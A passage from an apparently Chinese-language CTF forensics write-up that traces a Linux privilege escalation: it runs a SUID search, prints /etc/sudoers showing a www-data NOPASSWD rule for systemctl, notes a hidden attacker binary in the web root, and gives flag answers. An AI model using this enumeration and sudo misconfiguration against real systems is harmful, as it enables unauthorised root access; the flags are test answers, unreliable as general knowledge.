flag{8fd82b8864d71ed7fa12b59e6e34cd1c}
```

# Q10

因为什么文件中的漏洞配置，导致了攻击者成功执行命令并提权。提交该文件的小写md5值，格式flag{md5}

配置漏洞提权，查看SUID和SUDO

```
root@ubuntu18:/var/lib/mysql# find / -user root -perm -4000 2>/dev/null
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/openssh/ssh-keysign
/usr/bin/gpasswd
/usr/bin/traceroute6.iputils
/usr/bin/pkexec
/usr/bin/passwd
/usr/bin/newuidmap
/usr/bin/sudo
/usr/bin/newgrp
/usr/bin/newgidmap
/usr/bin/chsh
/usr/bin/chfn
/bin/umount
/bin/su
/bin/ping
/bin/fusermount
/bin/mount
```

`/usr/bin/sudo`

查看`cat /etc/sudoers`，文件作用

- 定义哪些用户/用户组可以使用sudo命令
- 指定用户可以以哪些权限运行哪些命令
- 控制sudo命令的执行环境

```
root@ubuntu18:/var/lib/mysql# cat /etc/sudoers
#
# This file MUST be edited with the 'visudo' command as root.
#
# Please consider adding local content in /etc/sudoers.d/ instead of
# directly modifying this file.
#
# See the man page for details on how to write a sudoers file.
#
Defaults        env_reset
Defaults        mail_badpass
Defaults        secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin"

# Host alias specification

# User alias specification

# Cmnd alias specification

# User privilege specification
root    ALL=(ALL:ALL) ALL
www-data ALL=(root) NOPASSWD: /bin/systemctl status apache2.service
# Members of the admin group may gain root privileges
%admin ALL=(ALL) ALL

# Allow members of group sudo to execute any command
%sudo   ALL=(ALL:ALL) ALL

# See sudoers(5) for more information on "#include" directives:

#includedir /etc/sudoers.d
[1]+  Exit 1                  /var/www/html/plugins/".       "/is.world  (wd: ~)
(wd now: /var/lib/mysql)
```

配置允许`www-data`用户以`root`身份执行特点的`systemctl`命令，可见

```
md5sum /etc/sudoers

flag{6585817513b0ea96707ebb0d04d6aeff}
```
